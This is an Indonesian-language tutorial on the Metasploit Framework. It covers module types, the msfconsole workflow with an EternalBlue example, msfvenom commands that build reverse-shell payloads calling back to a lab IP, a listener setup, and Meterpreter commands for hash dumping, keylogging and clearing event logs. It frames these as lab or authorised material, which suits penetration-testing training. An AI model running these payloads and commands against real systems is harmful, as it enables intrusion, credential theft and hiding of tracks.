# Metasploit Framework — Inti Penggunaan (Bagian II)

Disinkronkan dengan dokumentasi resmi `https://docs.metasploit.com/`.

## 6. Arsitektur Metasploit

Metasploit menyatukan ribuan modul dalam satu antarmuka konsisten. Jenis modul:

| Jenis | Fungsi | Contoh path |
|-------|--------|-------------|
| **exploit** | Memicu kerentanan untuk mengeksekusi payload | `exploit/windows/smb/ms17_010_eternalblue` |
| **auxiliary** | Scan, enumerasi, fuzz, DoS (tanpa payload) | `auxiliary/scanner/smb/smb_version` |
| **payload** | Kode yang berjalan setelah eksploitasi | `windows/x64/meterpreter/reverse_tcp` |
| **encoder** | Mengubah bentuk payload (mis. hindari bad char) | `x86/shikata_ga_nai` |
| **nop** | NOP sled | `x86/opty2` |
| **post** | Aksi pasca-eksploitasi pada sesi | `post/windows/gather/hashdump` |
| **evasion** | Membangun artefak penghindar deteksi | `evasion/windows/...` |

**Payload staged vs stageless**: `windows/meterpreter/reverse_tcp` (staged,
dikirim bertahap via stager) vs `windows/meterpreter_reverse_tcp` (stageless,
satu blob). **Ranking exploit**: `excellent` > `great` > `good` > ... >
`manual` (semakin tinggi, semakin aman/andal).

Komponen: `msfconsole` (CLI utama), `msfvenom` (generator payload), `msfdb`
(database), `msfrpcd` (layanan RPC untuk otomasi), pustaka Rex/Framework (Ruby).

## 7. Instalasi & antarmuka msfconsole

- Pasang via **installer nightly Rapid7** atau bawaan **Kali**. Jalankan dengan
  `msfconsole`. Prompt: `msf6 >`.
- Alur inti menjalankan modul (resmi):

  ```
  msf6 > search eternalblue           # cari modul (gunakan operator: name:, type:, cve:, platform:)
  msf6 > use exploit/windows/smb/ms17_010_eternalblue
  msf6 exploit(...) > info             # baca deskripsi, opsi, target, referensi
  msf6 exploit(...) > show options     # lihat opsi (RHOSTS, RPORT, LHOST, PAYLOAD, ...)
  msf6 exploit(...) > show targets     # daftar target yang didukung
  msf6 exploit(...) > set RHOSTS 192.168.56.101
  msf6 exploit(...) > set LHOST 192.168.56.1
  msf6 exploit(...) > setg LHOST 192.168.56.1   # set global (berlaku lintas modul)
  msf6 exploit(...) > check            # verifikasi rentan TANPA eksploitasi (bila didukung)
  msf6 exploit(...) > run              # atau: exploit   (jalankan)
  msf6 exploit(...) > back             # keluar dari konteks modul
  ```

- Operator pencarian: `search type:exploit platform:windows cve:2017 smb`.
- **Inline options**: `run RHOSTS=127.0.0.1`. **Jobs**: `jobs`, `jobs -k <id>`.
- Debug HTTP: `set HTTPTrace true`. Bantuan: `help`, `?`, `<perintah> -h`.

## 8. Database, workspace, manajemen data

- Inisialisasi: `msfdb init` lalu `msfdb start`; cek dengan `db_status`.
- **Workspace** memisahkan data per-engagement: `workspace -a klienA`,
  `workspace klienA`, `workspace -d lama`.
- Impor hasil scan & enumerasi:
  - `db_nmap -sV -p- 192.168.56.0/24` (jalankan Nmap dari dalam msfconsole, hasil masuk DB).
  - `db_import hasil.xml`.
- Query data: `hosts`, `services`, `vulns`, `creds`, `loot`, `notes`.
- Isi RHOSTS dari DB: `hosts -R` atau `services -p 445 -R`.

## 9. Payload, msfvenom, dan encoder

`msfvenom` menggabungkan pembuatan payload + encoding (menggantikan msfpayload &
msfencode sejak 2015). Flag utama (dari docs resmi):

| Flag | Arti |
|------|------|
| `-p <payload>` | pilih payload (`-p -` baca dari STDIN) |
| `LHOST= / LPORT=` | opsi payload sebagai pasangan `key=value` |
| `-f <format>` | format keluaran: `exe`, `elf`, `raw`, `php`, `psh`, `apk`, ... |
| `-o <file>` | simpan ke berkas |
| `-e <encoder>` | encoder (mis. `x86/shikata_ga_nai`) |
| `-i <n>` | iterasi encoding (**bukan** jaminan evasi AV) |
| `-b '\x00...'` | bad chars yang dihindari (msfvenom pilih encoder otomatis) |
| `-x <exe>` | template executable kustom; `-k` jalankan sebagai thread baru |
| `-a / --platform` | arsitektur & platform |
| `-n <len>` | NOP sled; `--smallest` cari hasil terkecil |
| `-l <type>` | daftar: `payloads`, `encoders`, `nops`, `formats`, `platforms`, `archs`, `all` |

Contoh (untuk LAB/IZIN):

```bash
msfvenom -p linux/x64/meterpreter/reverse_tcp   LHOST=192.168.56.1 LPORT=4444 -f elf -o uji.elf
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.56.1 LPORT=4444 -f exe -o uji.exe
msfvenom -p php/meterpreter/reverse_tcp         LHOST=192.168.56.1 LPORT=4444 -f raw -o uji.php
msfvenom -p python/meterpreter/reverse_tcp      LHOST=192.168.56.1 LPORT=4444 -f raw -o uji.py
msfvenom --list payloads   # | --list formats | --list encoders
```

**Handler** untuk menerima koneksi balik:

```
use exploit/multi/handler
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST 192.168.56.1
set LPORT 4444
run -j          # -j jalankan sebagai job latar
```

> Catatan: encoding/iterasi **bukan** metode evasi AV yang andal. Materi evasi di
> sini hanya untuk memahami deteksi (lihat `pertahanan-pelaporan.md`).

## 10. Meterpreter secara mendalam

Payload pasca-eksploitasi serbaguna yang berjalan **in-memory**. Perintah inti:

| Perintah | Fungsi |
|----------|--------|
| `sysinfo` | info sistem target |
| `getuid` | identitas pengguna saat ini |
| `getprivs` | hak istimewa yang dimiliki |
| `getsystem` | coba naik ke SYSTEM (Windows) |
| `ps` / `migrate <pid>` | daftar proses / pindah ke proses lain |
| `hashdump` | dump hash kredensial (butuh hak cukup) |
| `shell` | drop ke shell OS |
| `upload` / `download` | transfer berkas |
| `screenshot` / `webcam_snap` | tangkap layar / kamera (bila ada) |
| `keyscan_start` / `keyscan_dump` | perekam ketikan |
| `portfwd add -l 3389 -p 3389 -r <ip>` | port forwarding |
| `run post/<modul>` | jalankan modul post |
| `background` / `sessions` | taruh sesi di latar / kelola sesi |
| `idletime` | berapa lama pengguna idle |
| `clearev` | bersihkan event log (catat implikasi forensik) |
| `exit` | akhiri sesi |

**Manajemen sesi dari msfconsole**: `sessions -l` (daftar), `sessions -i <id>`
(interaksi), `sessions -u <id>` (upgrade shell→Meterpreter),
`sessions -k <id>` (tutup).

Modul post berguna: `post/multi/recon/local_exploit_suggester` (saran privesc),
`post/windows/gather/hashdump`, `post/linux/gather/hashdump`,
`post/multi/manage/autoroute` (pivoting), `post/windows/manage/migrate`.
